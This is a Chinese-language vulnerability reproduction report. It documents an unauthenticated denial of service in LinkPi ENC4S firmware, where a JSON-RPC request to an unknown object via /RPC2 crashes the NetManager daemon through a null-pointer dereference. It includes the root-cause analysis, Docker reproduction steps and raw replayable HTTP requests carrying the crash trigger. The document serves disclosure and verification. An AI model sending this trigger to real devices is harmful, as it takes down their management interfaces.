# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENC4S 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4S（HiSilicon SS524V100，ARM32 EABI5），固件 build **20260930**
  （镜像 digest：`sha256:cfd6cf2325a6f96298ec8e67e22d7512baa696d18443fac198f117029558069b`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call`（ENC4S 地址约 0x2e054）在 method 名未找到对象/方法的分支把结果指针写 0，随后在 0x2e260 处 `ldr r0,[sp,#0x90]; ldr r3,[r0]` 对空指针解引用。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权。
  - 与已交付的 Monitor 入口（`VULN-jsonrpc-null-deref-dos`，`/RPC6`，`remote.getState` 基线）
    是同一个 `libLinkBase` 缺陷的两条入口；本条登记 NetManager（`/RPC2`）入口。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未知对象（如 `rpcz_b6bf5c97.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后同一 method 与基线 `net.getState` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`net.getState` → 200 JSON-RPC result（NetManager 注册了 `net` 对象，`gw:"eth0"`）。
  - 对照：`net.no_such_function_zz` → 200 `{"result": null}`（已知对象 + 未知函数不崩）。
  - 触发后：`net.getState` 再请求返回 502（daemon 已崩，容器内没有 app.sh 守护循环）。
  - 对照：`GET /dashboard.php` 触发前后均 302 `/login.php`（nginx + php-fpm 不受影响）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `52b4497fe1ade1505e116607d06a91b676233a042c67c458f7d7aea75e4562d6`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager（`. /etc/profile; /qemu-arm-static /link/bin/NetManager`）。
- 与 ENC4S 已有条目的关系：ENC4S 的 `VULN-jsonrpc-null-deref-dos` 实测的是 `/RPC6` → `/link/bin/Monitor`（`remote.getState`）；本条实测 `/RPC2` → `/link/bin/NetManager`（`net.getState`）。两者链接同一个 `libLinkBase.so.1.0.0`（sha256 `5ad6d9247934d9e55db3cab3fd04985cc6af5abecd744c58e896a7a29912156e`），同一 `JsonRPCServer::call` 缺陷。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 不依赖登录会话/凭据；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4s-20260930.zip`（234,658,834 字节，下载于 2026-12-20，来源
  `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-enc4s-20260930.zip`，Last-Modified 2026-10-29）
  - zip sha256：`82655833bbbec3a42869fffafd3d2312dcb9f29714fc54b6bc8898d01ebda657`
  - `rootfs.ext4`（Android sparse ext4，462,552,336 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`be7f985fa49f686e41a5da2437e945af571e0ae486fe2fa371d9f493dac2c7c7`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`4dc97b54e274624161987487e637fe4051ca4b48eee8bd58a2877aaf1cadcb9b`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对：`/link/webflex`（全部 PHP）、`/usr/nginx`、`/usr/php`、`/usr/lib/libLinkBase.so.1.0.0`
    与同批 SS524V100 机型（DP01/UVC2/ENC1V3）逐字节一致 `libLinkBase` sha256
    `5ad6d9247934d9e55db3cab3fd04985cc6af5abecd744c58e896a7a29912156e`
    （`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc4s:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:cfd6cf2325a6f96298ec8e67e22d7512baa696d18443fac198f117029558069b`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、PHP/8.0.28、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（等价于真机 init.sh 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4s_20260930 linkpi-enc4s:20260930
PORT=$(docker port linkpi_enc4s_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc4s_20260930 /hostbin/busybox sh -c \
  '. /etc/profile >/dev/null 2>&1; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}

```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=854787bd4b7f4670d59ee4fd2c5d2b14; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_b6bf5c97.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃（0x2e260 `ldr r3,[r0]`））

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_b6bf5c97.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>

```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>

```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7d742fe5e833621424f4b335
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6ac321e9e55eba746e738edaa6b535eb; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `52b4497fe1ade1505e116607d06a91b676233a042c67c458f7d7aea75e4562d6`
- nonce：`RV-7d742fe5e833621424f4b335`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58022`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`；时间窗 2026-12-20T03:48:21Z – 2026-12-20T03:48:22Z；`evidence/MAP.tsv` 已登记
- HTTP 摘要（`tshark -Y http`）：请求 6 条（帧 6/20/33/46/60/73）；响应 6 条（帧 9(200)/23(200)/35(302)/49(502)/63(502)/75(302)）
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_b6bf5c97.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的
  `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `POST /RPC2 net.getState` | 200 JSON-RPC result | 200，`gw:"eth0"` |
| 对照 1 | `POST /RPC2 net.no_such_function_zz` | 200 result/null（已知 object 不崩） | 200 `{"result":null}` |
| 对照 2 | `GET /dashboard.php` | 302 `/login.php` | 302 |
| 触发 | `POST /RPC2 rpcz_b6bf5c97.no_such_method` | 502（daemon 崩溃） | 502 |
| 复查 | `POST /RPC2 net.getState` | 仍 502 | 502 |
| 对照 3 | `GET /dashboard.php`（触发后） | 仍 302 | 302 |

判定：**PASS**（对照组证明「已知 object + 未知 function」不崩，而「未登记 object」使 daemon
崩溃且不自行恢复；HTTP 200 不单独作为成功依据，须看响应体业务值与后续 502）。

## 7. 没测 / 未成功的部分（如实边界）

- 只实测了 NetManager（`/RPC2`）；其余 `/RPC*` 后端容器内未运行，未逐个做崩溃实测。
- 未测真实设备上 `app.sh` `start_monitor` 每 3 秒重启 NetManager 的窗口与可观测性。
- 未测连续发送触发器是否能把 NetManager 压到无法启动（每次启动到监听之间是否存在竞态）。
- 未找到该崩溃配合的 RCE/持久化路径（判定为进程级 DoS）。
- **扩展检索**：本轮是跨机型补齐已交付条目的轮次，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同根因已交付机型（ARM32：DP01）：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 同根因已交付机型（aarch64：ENC2V2 SS528 / ENC4 HI3531DV200）：
  `/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`、
  `/Users/xuan/SEC/chat/linkpi_enc4_hi3531dv200_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_enc4s_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- `/link/shell/init.sh`（`/link/bin/NetManager &`）、`/usr/nginx/conf/web.conf`（`/RPC2` → `http://127.0.0.1:6002/RPC`）
- `/usr/lib/libLinkBase.so.1.0.0`（sha256 `5ad6d9247934d9e55db3cab3fd04985cc6af5abecd744c58e896a7a29912156e`）：
  `JsonRPCServer::call` 约 0x2e054、0x2e260 `ldr r0,[sp,#0x90]; ldr r3,[r0]` 空指针
